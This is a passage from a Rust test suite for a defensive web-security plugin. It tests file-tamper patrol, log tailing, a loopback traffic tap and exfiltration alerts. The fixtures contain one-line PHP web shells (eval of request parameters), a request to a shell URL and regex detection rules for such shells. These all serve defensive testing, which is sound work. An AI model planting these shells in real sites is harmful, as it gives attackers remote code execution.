    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"].as_u64(), Some(0), "{}", v);
}

/// 巡逻线程周期（defmon_tick 直调——线程体语义；on_start 才拉真线程，测试
/// 直调免时序）：欲态缺席静默跳过 → 启用后到期即跑 quiet 扫描（变化落史
/// 册 + last_cycle 投影）→ 未到期跳过 → estop 冻结。
#[test]
fn defense_patrol_tick_semantics() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop.clone());

    // 欲态缺席：tick 静默跳过（不炸、无 last_cycle）。
    st.engine.defmon_tick();
    let r = call_defense(&st, r#"{"action":"mon_status"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert!(v["last_cycle"].is_null(), "缺席欲态 tick 无周期: {}", v);

    // 基线 + 篡改 + 启用巡逻（interval=30 下限，due=0 装载即重臂）。
    let r = call_defense(&st, r#"{"action":"mon_baseline"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    std::fs::write(
        env.data_dir
            .parent()
            .unwrap()
            .join("www")
            .join("shell1.php"),
        "<?php eval($_REQUEST['patrol']); ?>",
    )
    .unwrap();
    let r = call_defense(
        &st,
        r#"{"action":"mon_watch","enabled":true,"interval_secs":30}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);

    // 到期 tick：quiet 扫描检出篡改——变化史 +1、last_cycle quiet 投影。
    st.engine.defmon_tick();
    let r = call_defense(&st, r#"{"action":"mon_changes"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"].as_u64(), Some(1), "quiet 扫描变化落史册: {}", v);
    let r = call_defense(&st, r#"{"action":"mon_status"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let last = &v["last_cycle"];
    assert!(!last.is_null(), "last_cycle 投影: {}", v);
    assert_eq!(last["counts"]["modified"].as_u64(), Some(1), "{}", last);

    // 未到期（30s 间隔）：立即再 tick 跳过——last_cycle 不变。
    st.engine.defmon_tick();
    let r2 = call_defense(&st, r#"{"action":"mon_status"}"#);
    let v2: serde_json::Value = serde_json::from_str(&r2.content).unwrap();
    assert_eq!(
        v2["last_cycle"]["ts_ms"], last["ts_ms"],
        "未到期 tick 静默跳过"
    );

    // estop 冻结：重开引擎（独立 due）+ 启用 + 急停 → tick 跳过。
    let env2 = make_env();
    let estop2 = Arc::new(AtomicBool::new(false));
    let st2 = plugin_state(&env2, Some(fake_llm_success), estop2.clone());
    let r = call_defense(&st2, r#"{"action":"mon_baseline"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let r = call_defense(
        &st2,
        r#"{"action":"mon_watch","enabled":true,"interval_secs":30}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    estop2.store(true, Ordering::SeqCst);
    st2.engine.defmon_tick();
    estop2.store(false, Ordering::SeqCst);
    // 释放后读投影：冻结期间 tick 被跳过——last_cycle 仍缺席。
    let r = call_defense(&st2, r#"{"action":"mon_status"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert!(v["last_cycle"].is_null(), "estop 冻结周期: {}", v);
}

/// 批次四 B 监听件分发契约：必填布尔/路径表/端口目标参数闸 + upstream
/// 形态闸 + 空枚举清单十四项 + 未知子动作结构化拒绝。
#[test]
fn defense_batch_b_dispatch_contract() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // log_listen 缺 enabled → 结构化拒绝。
    let r = call_defense(&st, r#"{"action":"log_listen"}"#);
    assert!(
        r.is_error && r.content.contains("缺少必填布尔参数: enabled"),
        "got: {}",
        r.content
    );

    // log_listen 启用无 paths（无欲态可沿用）→ 启用必带路径表。
    let r = call_defense(&st, r#"{"action":"log_listen","enabled":true}"#);
    assert!(
        r.is_error && r.content.contains("启用日志监听必须给 paths"),
        "got: {}",
        r.content
    );

    // tap_listen 缺 enabled → 结构化拒绝。
    let r = call_defense(&st, r#"{"action":"tap_listen"}"#);
    assert!(
        r.is_error && r.content.contains("缺少必填布尔参数: enabled"),
        "got: {}",
        r.content
    );

    // tap_listen 启用缺 port/upstream（无欲态可沿用）→ 必填参数拒绝。
    let r = call_defense(&st, r#"{"action":"tap_listen","enabled":true}"#);
    assert!(
        r.is_error && r.content.contains("listen_port"),
        "got: {}",
        r.content
    );
    let r = call_defense(
        &st,
        r#"{"action":"tap_listen","enabled":true,"listen_port":0}"#,
    );
    assert!(
        r.is_error && r.content.contains("upstream"),
        "got: {}",
        r.content
    );

    // tap_listen 端口越档 loud 拒（as u16 静默回绕防线）。
    let r = call_defense(
        &st,
        r#"{"action":"tap_listen","enabled":true,"listen_port":70000,"upstream":"127.0.0.1:9000"}"#,
    );
    assert!(
        r.is_error && r.content.contains("listen_port 越档"),
        "got: {}",
        r.content
    );

    // tap_listen upstream 形态闸：无冒号 / 空主机 / 端口 0 / 端口非法。
    for bad in [
        r#"{"action":"tap_listen","enabled":true,"listen_port":0,"upstream":"127.0.0.1"}"#,
        r#"{"action":"tap_listen","enabled":true,"listen_port":0,"upstream":":9000"}"#,
        r#"{"action":"tap_listen","enabled":true,"listen_port":0,"upstream":"127.0.0.1:0"}"#,
        r#"{"action":"tap_listen","enabled":true,"listen_port":0,"upstream":"127.0.0.1:abc"}"#,
    ] {
        let r = call_defense(&st, bad);
        assert!(r.is_error, "形态闸应拒: {bad} got: {}", r.content);
    }

    // 空枚举清单三十项（含批次四 E 现场件两子动作；契约随动作面演进而更新）。
    let r = call_defense(&st, r#"{"action":""}"#);
    assert!(
        r.is_error && r.content.contains("30 子动作"),
        "got: {}",
        r.content
    );
    assert!(
        r.content.contains("log_listen") && r.content.contains("listen_status"),
        "got: {}",
        r.content
    );

    // 未知子动作。
    let r = call_defense(&st, r#"{"action":"tap_nope"}"#);
    assert!(
        r.is_error && r.content.contains("未知 defense action"),
        "got: {}",
        r.content
    );
}

/// 日志监听全链（logtail_tick 直调——线程体语义）：tail-only 首见跳历史
/// → 半行不消费 → 补齐换行收割 → 规则命中落语料（face=defense source=log）
/// → 轮转重置从新末尾续起 → 停用清偏移（停用窗口不回放）。
#[test]
fn defense_logtail_full_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // defense 规则面（同款强信号规则——命中落语料议题）。
    let defense_rules = serde_json::json!({
        "rule_version": 1,
        "suggestions_vocab": ["probe", "track", "ignore"],
        "rules": [
            {"id": "s-eval-request", "layer": "strong",
             "match": {"kind": "content_regex", "value": "eval\\s*\\(\\s*\\$_(POST|GET|REQUEST)"},
             "suggestion": "probe"}
        ]
    });
    std::fs::create_dir_all(env.config_dir.join("rules").join("defense")).unwrap();
    std::fs::write(
        env.config_dir
            .join("rules")
            .join("defense")
            .join("web.json"),
        defense_rules.to_string(),
    )
    .unwrap();

    // 历史内容含一行命中——tail-only 首见必须整体跳过（不回放）。
    let log = env.data_dir.parent().unwrap().join("app.log");
    std::fs::write(&log, "boot ok\nOLD eval($_REQUEST['pre']);\n").unwrap();
    let args = serde_json::json!({
        "action": "log_listen",
        "enabled": true,
        "paths": [log.to_string_lossy().to_string()],
    });
    let r = call_defense(&st, &args.to_string());
    assert!(!r.is_error, "got: {}", r.content);

    // 首见 tick：偏移 = 当前长度——历史不回放（含历史命中行）。
    st.engine.logtail_tick();
    let r = call_defense(&st, r#"{"action":"log_events"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"].as_u64(), Some(0), "tail-only 首见零收割: {}", v);

    // 半行（无换行）不消费。
    {
        use std::io::Write as _;
        let mut f = std::fs::OpenOptions::new().append(true).open(&log).unwrap();
        let _ = f.write_all(b"half lin");
    }
    st.engine.logtail_tick();
    let r = call_defense(&st, r#"{"action":"log_events"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"].as_u64(), Some(0), "半行不消费: {}", v);

    // 补齐换行 → 收割整行。
    {
        use std::io::Write as _;
        let mut f = std::fs::OpenOptions::new().append(true).open(&log).unwrap();
        let _ = f.write_all(b"e appended\n");
    }
    st.engine.logtail_tick();
    let r = call_defense(&st, r#"{"action":"log_events"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"].as_u64(), Some(1), "{}", v);
    assert_eq!(v["items"][0]["line"], "half line appended", "{}", v);

    // 规则命中行 → 语料议题 face=defense source=log。
    {
        use std::io::Write as _;
        let mut f = std::fs::OpenOptions::new().append(true).open(&log).unwrap();
        let _ = f.write_all(b"php eval($_REQUEST['zz']); done\n");
    }
    st.engine.logtail_tick();
    let r = call_defense(&st, r#"{"action":"log_events"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"].as_u64(), Some(2), "{}", v);
    let hit = &v["items"][1];
    assert_eq!(hit["rule_id"], "s-eval-request", "{}", hit);
    assert_eq!(hit["layer"], "strong");
    let r = call_tool(&st, r#"{"action":"issue_list","limit":100}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let logs: Vec<&serde_json::Value> = v["items"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|x| x["face"] == "defense" && x["source"] == "log")
        .collect();
    assert_eq!(logs.len(), 1, "logtail 语料议题: {}", v);

    // 轮转重置：文件变短 → 从新末尾续起（本轮内容跳过，下轮增量收割）。
    std::fs::write(&log, "rotated-away\n").unwrap();
    st.engine.logtail_tick();
    let r = call_defense(&st, r#"{"action":"log_events"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"].as_u64(), Some(2), "轮转当轮零收割: {}", v);
    {
        use std::io::Write as _;
        let mut f = std::fs::OpenOptions::new().append(true).open(&log).unwrap();
        let _ = f.write_all(b"fresh after rotation\n");
    }
    st.engine.logtail_tick();
    let r = call_defense(&st, r#"{"action":"log_events"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"].as_u64(), Some(3), "{}", v);
    assert_eq!(
        v["items"][2]["line"], "fresh after rotation",
        "轮转后只收增量: {}",
        v
    );

    // 停用清偏移：再启用 = tail-only 新起点（停用窗口不回放）。
    let r = call_defense(&st, r#"{"action":"log_listen","enabled":false}"#);
    assert!(!r.is_error, "got: {}", r.content);
    {
        use std::io::Write as _;
        let mut f = std::fs::OpenOptions::new().append(true).open(&log).unwrap();
        let _ = f.write_all(b"while disabled\n");
    }
    let r = call_defense(&st, r#"{"action":"log_listen","enabled":true}"#);
    assert!(!r.is_error, "沿用现有欲态路径: {}", r.content);
    st.engine.logtail_tick();
    let r = call_defense(&st, r#"{"action":"log_events"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"].as_u64(), Some(3), "停用窗口不回放: {}", v);
}

/// 流量 tap 真回环链（tap_tick 直调 + 真连接）：port 0 临时绑定 → 客户端
/// 经 tap 转发 upstream（双向字节流）→ 上行首部摘要旁路记录（规则命中落
/// 语料 source=tap）→ estop 停听监听摘除端口释放 → 停用欲态落盘。
#[test]
fn defense_tap_loopback_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop.clone());

    // defense 规则面：命中请求中的 eval 调用。
    let defense_rules = serde_json::json!({
        "rule_version": 1,
        "suggestions_vocab": ["probe", "track", "ignore"],
        "rules": [
            {"id": "s-eval-request", "layer": "strong",
             "match": {"kind": "content_regex", "value": "eval\\s*\\("},
             "suggestion": "probe"}
        ]
    });
    std::fs::create_dir_all(env.config_dir.join("rules").join("defense")).unwrap();
    std::fs::write(
        env.config_dir
            .join("rules")
            .join("defense")
            .join("web.json"),
        defense_rules.to_string(),
    )
    .unwrap();

    // upstream：真 TcpListener（临时端口）——收请求原样存证 + 回两字节。
    let upstream = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let up_addr = upstream.local_addr().unwrap();
    let (up_tx, up_rx) = std::sync::mpsc::channel::<Vec<u8>>();
    std::thread::spawn(move || {
        use std::io::{Read as _, Write as _};
        let Ok((mut s, _)) = upstream.accept() else {
            return;
        };
        let mut buf = [0u8; 4096];
        if let Ok(n) = s.read(&mut buf) {
            let _ = up_tx.send(buf[..n].to_vec());
            let _ = s.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok");
        }
        // 保持读直到对端关闭（下行拆链语义收尾）。
        let _ = s.read(&mut buf);
    });

    // tap 启用（bind 回环 port 0 = 临时端口——共享机不撞端口）。
    let args = serde_json::json!({
        "action": "tap_listen",
        "enabled": true,
        "listen_port": 0,
        "upstream": format!("127.0.0.1:{}", up_addr.port()),
    });
    let r = call_defense(&st, &args.to_string());
    assert!(!r.is_error, "got: {}", r.content);
    eprintln!("[tap] 已启用");

    // tick → 绑定生效，listen_status 投影实绑地址。
    st.engine.tap_tick();
    eprintln!("[tap] 首 tick 完成");
    let r = call_defense(&st, r#"{"action":"listen_status"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let bound = v["tap"]["bound"]
        .as_str()
        .expect("绑定地址投影")
        .to_string();
    assert!(!bound.is_empty(), "{}", v);

    // 泵线程（线程体语义：on_start 才拉真线程——测试侧复刻 250ms 泵；
    // estop 停听段前显式停泵，防停听后重绑竞态）。
    let pump_engine = std::sync::Arc::clone(&st.engine);
    let pump_stop = Arc::new(AtomicBool::new(false));
    let pump_stop2 = pump_stop.clone();
    let pump = std::thread::spawn(move || {
        while !pump_stop2.load(Ordering::SeqCst) {
            std::thread::sleep(Duration::from_millis(250));
            pump_engine.tap_tick();
        }
    });

    // 客户端经 tap 发请求（请求行含 eval——规则面命中）。
    let mut c = std::net::TcpStream::connect(bound.as_str()).unwrap();
    c.set_read_timeout(Some(Duration::from_millis(250)))
        .unwrap();
    {
        use std::io::Write as _;
        c.write_all(b"GET /shell.php?c=eval($_GET[1]) HTTP/1.1\r\nHost: target-host\r\n\r\n")
            .unwrap();
    }
    let mut resp = String::new();
    {
        use std::io::Read as _;
        let deadline = Instant::now() + Duration::from_secs(5);
        while resp.len() < 2 && Instant::now() < deadline {
            let mut b = [0u8; 512];
            match c.read(&mut b) {
                Ok(0) => break,
                Ok(n) => resp.push_str(&String::from_utf8_lossy(&b[..n])),
                // 读超时继续（deadline 才是闸——阻塞读永不回来已实证过）。
                Err(e)
                    if e.kind() == std::io::ErrorKind::WouldBlock
                        || e.kind() == std::io::ErrorKind::TimedOut =>
                {
                    continue;
                }
                Err(_) => break,
            }
        }
    }
    assert!(resp.contains("ok"), "转发回包: {resp}");
    eprintln!("[tap] 转发回包收到");
    drop(c);

    // upstream 收到原样请求（转发保真）。
    let seen = up_rx
        .recv_timeout(Duration::from_secs(5))
        .expect("upstream 收包");
    eprintln!("[tap] upstream 收包确认");
    let seen = String::from_utf8_lossy(&seen).to_string();
    assert!(
        seen.contains("GET /shell.php?c=eval($_GET[1])"),
        "转发保真: {seen}"
    );
    assert!(seen.contains("Host: target-host"), "Host 头保真: {seen}");

    // 摘要旁路记录：tap_events 出行 + 规则命中落语料（source=tap）。
    let mut rows = None;
    let deadline = Instant::now() + Duration::from_secs(5);
    while Instant::now() < deadline {
        let r = call_defense(&st, r#"{"action":"tap_events","limit":10}"#);
        let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
        if v["total"].as_u64().unwrap_or(0) >= 1 {
            rows = Some(v);
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    let v = rows.expect("tap_events 摘要行在超时内落盘");
    eprintln!("[tap] 摘要行落盘确认");
    assert_eq!(v["items"][0]["method"], "GET", "{}", v);
    assert_eq!(v["items"][0]["target"], "/shell.php?c=eval($_GET[1])");
    assert_eq!(v["items"][0]["host"], "target-host");
    assert_eq!(
        v["items"][0]["rule_id"], "s-eval-request",
        "规则命中: {}",
        v
    );
    let r = call_tool(&st, r#"{"action":"issue_list","limit":100}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let taps: Vec<&serde_json::Value> = v["items"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|x| x["face"] == "defense" && x["source"] == "tap")
        .collect();
    assert_eq!(taps.len(), 1, "tap 语料议题: {}", v);
    eprintln!("[tap] 语料议题确认");

    // 停泵（estop 停听段不容泵线程重绑竞态——停泵后停听态才可断言）。
    pump_stop.store(true, Ordering::SeqCst);
    let _ = pump.join();
    eprintln!("[tap] 泵线程已停");

    // estop 停听：监听摘除（bound 投影 null）+ 端口释放（连接被拒）。
    estop.store(true, Ordering::SeqCst);
    st.engine.tap_tick();
    estop.store(false, Ordering::SeqCst);
    eprintln!("[tap] estop 停听完成");
    let r = call_defense(&st, r#"{"action":"listen_status"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert!(v["tap"]["bound"].is_null(), "estop 停听监听摘除: {}", v);
    assert!(
        std::net::TcpStream::connect(bound.as_str()).is_err(),
        "端口已释放（连接应失败）"
    );

    // 停用 tap：欲态落盘 enabled=false（重启不复活）。
    let r = call_defense(&st, r#"{"action":"tap_listen","enabled":false}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["tap"]["enabled"], false);
    assert!(v["note"].as_str().unwrap().contains("监听已摘"));
}

// ---------------------------------------------------------------------------
// 防守翼批次四 C（外流告警 + 防守研判视图 + 跨面升格）
// ---------------------------------------------------------------------------

/// 批次 C 分发契约：exfil_watch enabled 必填 / 非法正则诚实拒绝（不静默
/// 纠偏不 panic）/ 合法形态回显 / 停用落盘 / exfil_scan/dj_summary 空态 /
/// 缺 action 列全二十五子动作 / 未知 action。
#[test]
fn defense_batch_c_dispatch_contract() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // enabled 缺席。
    let r = call_defense(&st, r#"{"action":"exfil_watch"}"#);
    assert!(
        r.is_error && r.content.contains("缺少必填布尔参数: enabled"),
        "got: {}",
        r.content
    );

    // 非法正则：启用时诚实拒绝（不 panic 不写盘）。
    let r = call_defense(
        &st,
        r#"{"action":"exfil_watch","enabled":true,"pattern":"([bad"}"#,
    );
    assert!(
        r.is_error && r.content.contains("外流形态正则不可编译"),
        "got: {}",
        r.content
    );

    // 合法自定义形态：回显 effective_pattern。
    let r = call_defense(
        &st,
        r#"{"action":"exfil_watch","enabled":true,"pattern":"pwd_[0-9]+"}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["enabled"], true);
    assert_eq!(v["pattern"], "pwd_[0-9]+");
    assert_eq!(v["effective_pattern"], "pwd_[0-9]+");

    // 停用：欲态落盘 enabled=false（pattern 保留——下次启用沿用）。
    let r = call_defense(&st, r#"{"action":"exfil_watch","enabled":false}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["enabled"], false);
    let disk = std::fs::read_to_string(env.data_dir.join("defense").join("exfil.json")).unwrap();
    let disk: serde_json::Value = serde_json::from_str(&disk).unwrap();
    assert_eq!(disk["enabled"], false);
    assert_eq!(disk["pattern"], "pwd_[0-9]+");

    // 空态补扫 / 研判视图。
    let r = call_defense(&st, r#"{"action":"exfil_scan"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["scanned"], 0);
    let r = call_defense(&st, r#"{"action":"dj_summary"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"], 0);
    assert_eq!(v["promote_ledger_rows"], 0);

    // 缺 action：报错列全三十子动作（批次四 E 现场件/hook 五子动作已接入）。
    let r = call_defense(&st, "{}");
    assert!(r.is_error);
    assert!(
        r.content.contains("30 子动作"),
        "缺 action 必须列三十子动作: {}",
        r.content
    );
    for a in [
        "exfil_watch",
        "exfil_scan",
        "dj_summary",
        "disp_suspend",
        "disp_resume",
        "disp_repush",
        "disp_list",
        "hd_audit",
        "hd_perms",
        "hd_firewall",
        "hd_check",
        "asset_push",
        "asset_remove",
        "asset_list",
        "hook_set",
        "hook_events",
    ] {
        assert!(r.content.contains(a), "缺 action 清单缺 {a}: {}", r.content);
    }

    // 未知 action。
    let r = call_defense(&st, r#"{"action":"exfil_ghost"}"#);
    assert!(
        r.is_error && r.content.contains("未知 defense action"),
        "got: {}",
        r.content
    );
}

/// 外流告警全链（批次 C D9）：缺省形态命中（flag 形）→ 语料议题
/// （source=exfil）+ 台账 + 行史 exfil 标记 → 同内容窗口去重（重复行不
/// 重复报）→ 异内容新报 → 补扫与 watch 共享去重窗口 → estop 冻结臂 →
/// 自定义形态切换生效。
#[test]
fn defense_exfil_watch_scan_dedup_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop.clone());

    // 启用（缺省形态 = 通用 flag 形）。
    let r = call_defense(&st, r#"{"action":"exfil_watch","enabled":true}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert!(
        v["effective_pattern"].as_str().unwrap().contains("flag"),
        "缺省形态通用 flag 形: {}",
        v
    );

    // 日志监听（同一份行史喂外流臂）。被监听应用先落空日志文件——后续 append 打开的前提。
    let log = env.data_dir.parent().unwrap().join("app.log");
    std::fs::write(&log, b"").unwrap();
    let args = serde_json::json!({
        "action": "log_listen",
        "enabled": true,
        "paths": [log.to_string_lossy().to_string()],
    });
    let r = call_defense(&st, &args.to_string());
    assert!(!r.is_error, "got: {}", r.content);
    // 首 tick 建基线（首见跳历史——空文件种子 offset=0），此后增量才收割。
    st.engine.logtail_tick();

    // 计数闭包直调引擎方法——estop 冻结段（工具面急停闸全拒）也要能读数
    // （「冻结周期零收割」断言本身要过急停闸取证据）。
    let rows_total = |st: &PluginState| -> u64 {
        match st.engine.log_events(100, 0) {
            Ok(v) => v["total"].as_u64().unwrap_or(0),
            Err(e) => panic!("log_events 报错: {e}"),
        }
    };
    let exfil_hits = |st: &PluginState| -> u64 {
        match st.engine.dj_summary() {
            Ok(v) => v["exfil"]["hits"].as_u64().unwrap_or(0),
            Err(e) => panic!("dj_summary 报错: {e}"),
        }
    };
    let exfil_issues = |st: &PluginState| -> usize {
        let r = call_tool(st, r#"{"action":"issue_list","limit":100}"#);
        serde_json::from_str::<serde_json::Value>(&r.content).unwrap()["items"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|x| x["face"] == "defense" && x["source"] == "exfil")
            .count()
    };

    // 第一行：flag 形命中 → 行史 exfil 标记 + 议题 + hits=1。
    {
        use std::io::Write as _;
        let mut f = std::fs::OpenOptions::new().append(true).open(&log).unwrap();
        let _ = f.write_all(b"stole flag{abc123} now\n");
    }
    st.engine.logtail_tick();
    let r = call_defense(&st, r#"{"action":"log_events","limit":10}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["items"][0]["exfil"], true, "{}", v);
    assert_eq!(rows_total(&st), 1);
    assert_eq!(exfil_hits(&st), 1);
    assert_eq!(exfil_issues(&st), 1, "外流语料议题 source=exfil");

    // 同内容重复行：窗口去重（行照落，exfil 标记 false，hits 不涨）。
    {
        use std::io::Write as _;
        let mut f = std::fs::OpenOptions::new().append(true).open(&log).unwrap();
        let _ = f.write_all(b"stole flag{abc123} now\n");
    }
    st.engine.logtail_tick();
    let r = call_defense(&st, r#"{"action":"log_events","limit":10}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["items"][1]["exfil"], false, "同内容窗口去重: {}", v);
    assert_eq!(rows_total(&st), 2);
    assert_eq!(exfil_hits(&st), 1, "去重后 hits 不涨");
    assert_eq!(exfil_issues(&st), 1);

    // 异内容：新命中。
    {
        use std::io::Write as _;
        let mut f = std::fs::OpenOptions::new().append(true).open(&log).unwrap();
        let _ = f.write_all(b"other flag{zzz9} tail\n");
    }
    st.engine.logtail_tick();
    assert_eq!(rows_total(&st), 3);
    assert_eq!(exfil_hits(&st), 2);
    assert_eq!(exfil_issues(&st), 2);

    // 补扫：对行史重过形态——全在去重窗口内（scanned=3 新命中 0 去重 3）。
    let r = call_defense(&st, r#"{"action":"exfil_scan"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["scanned"], 3, "{}", v);
    assert_eq!(v["hits"], 0, "补扫与 watch 共享去重窗口: {}", v);
    assert_eq!(v["deduped"], 3, "{}", v);
    assert_eq!(exfil_hits(&st), 2);

    // estop 冻结：tick 整体跳过（行不收，外流臂静默）→ release 恢复。
    estop.store(true, Ordering::SeqCst);
    {
        use std::io::Write as _;
        let mut f = std::fs::OpenOptions::new().append(true).open(&log).unwrap();
        let _ = f.write_all(b"brand new flag{est0p} x\n");
    }
    st.engine.logtail_tick();
    assert_eq!(rows_total(&st), 3, "estop 冻结周期零收割");
    estop.store(false, Ordering::SeqCst);
    st.engine.logtail_tick();
    assert_eq!(rows_total(&st), 4);
    assert_eq!(exfil_hits(&st), 3);

    // 自定义形态切换：flag 形不再命中，SECRET-xx 命中。
    let r = call_defense(
        &st,
        r#"{"action":"exfil_watch","enabled":true,"pattern":"SECRET-[0-9]{2,}"}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    {
        use std::io::Write as _;
        let mut f = std::fs::OpenOptions::new().append(true).open(&log).unwrap();
        let _ = f.write_all(b"leak SECRET-42 out\n");
    }
    st.engine.logtail_tick();
    let r = call_defense(&st, r#"{"action":"log_events","limit":10}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["items"][4]["exfil"], true, "自定义形态命中: {}", v);
    assert_eq!(exfil_hits(&st), 4);

    // 台账：四条唯一命中 = 四行（去重不落台账）。
    let ledger = std::fs::read_to_string(env.data_dir.join("defense").join("exfil.jsonl"))
        .unwrap_or_default();
    let ledger_lines = ledger.lines().filter(|l| !l.trim().is_empty()).count();
    assert_eq!(ledger_lines, 4, "台账行数 = 唯一命中数: {ledger}");
    assert!(ledger.contains("SECRET-42"), "台账含命中摘录");

    // 研判视图聚合（按来源）。
    let r = call_defense(&st, r#"{"action":"dj_summary"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["by_source"]["exfil"]["total"], 4, "{}", v);
    assert_eq!(v["by_source"]["exfil"]["pending"], 4);
    assert_eq!(v["exfil"]["state"]["enabled"], true);
    assert_eq!(v["exfil"]["state"]["pattern"], "SECRET-[0-9]{2,}");
    assert_eq!(v["exfil"]["ledger_rows"], 4);
}

/// 跨面升格全链（批次 C）：攻击翼扫描立攻击面议题 → 防守翼监控立同内容
/// 防守议题 → whitelist/miss_judged 确认 = 升格（关联同指纹/同路径攻击面
/// 议题 + 台账行 + 建议随附）→ false_positive 否认不升格 → 幂等同值不再
/// 重复升格。
#[test]
fn defense_cross_face_promote_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // defense 规则面（监控臂规则命中落防守语料）。
    let defense_rules = serde_json::json!({
        "rule_version": 1,
        "suggestions_vocab": ["probe", "track", "ignore"],
        "rules": [
            {"id": "s-eval-request", "layer": "strong",
             "match": {"kind": "content_regex", "value": "eval\\s*\\(\\s*\\$_(POST|GET|REQUEST)"},
             "suggestion": "probe"}
        ]
    });
    std::fs::create_dir_all(env.config_dir.join("rules").join("defense")).unwrap();
    std::fs::write(
        env.config_dir
            .join("rules")
            .join("defense")
            .join("web.json"),
        defense_rules.to_string(),
    )
    .unwrap();

    // 基线 → 篡改 shell1 落新内容 → 攻击面扫描立同内容攻击议题 → 防守
    // 监控立同内容防守议题（同 md5 同路径——升格关联键）。
    let r = call_defense(&st, r#"{"action":"mon_baseline"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let www = env.base.join("www");
    std::fs::write(
        www.join("shell1.php"),
        "<?php eval($_REQUEST['tamper-1']); ?>",
    )
    .unwrap();
    let r = call_tool(&st, r#"{"action":"scan_start"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let scan_id: String = serde_json::from_str::<serde_json::Value>(&r.content).unwrap()["scan_id"]
        .as_str()
        .unwrap()
        .to_string();
    let record = wait_scan_done(&st, &scan_id);
    assert_eq!(record["status"], "completed");
    let r = call_defense(&st, r#"{"action":"mon_scan"}"#);
    assert!(!r.is_error, "got: {}", r.content);

    // 议题两族同册：攻击 shell1 + 防守 monitor（同 md5 同路径）。
    let r = call_tool(&st, r#"{"action":"issue_list","limit":100}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let items = v["items"].as_array().unwrap();
    let attack = items
        .iter()
        .find(|x| x["face"] == "attack" && x["path"] == "shell1.php")
        .expect("攻击面 shell1 议题");
    let defense = items
        .iter()
        .find(|x| x["face"] == "defense" && x["source"] == "monitor")
        .expect("防守面 monitor 议题");
    assert_eq!(
        attack["content_md5"], defense["content_md5"],
        "同内容同指纹（升格关联键）"
    );
    let attack_id = attack["issue_id"].as_str().unwrap().to_string();
    let defense_id = defense["issue_id"].as_str().unwrap().to_string();
    let promote_rows = || -> usize {
        std::fs::read_to_string(env.data_dir.join("defense").join("promote.jsonl"))
            .unwrap_or_default()
            .lines()
            .filter(|l| !l.trim().is_empty())
            .count()
    };
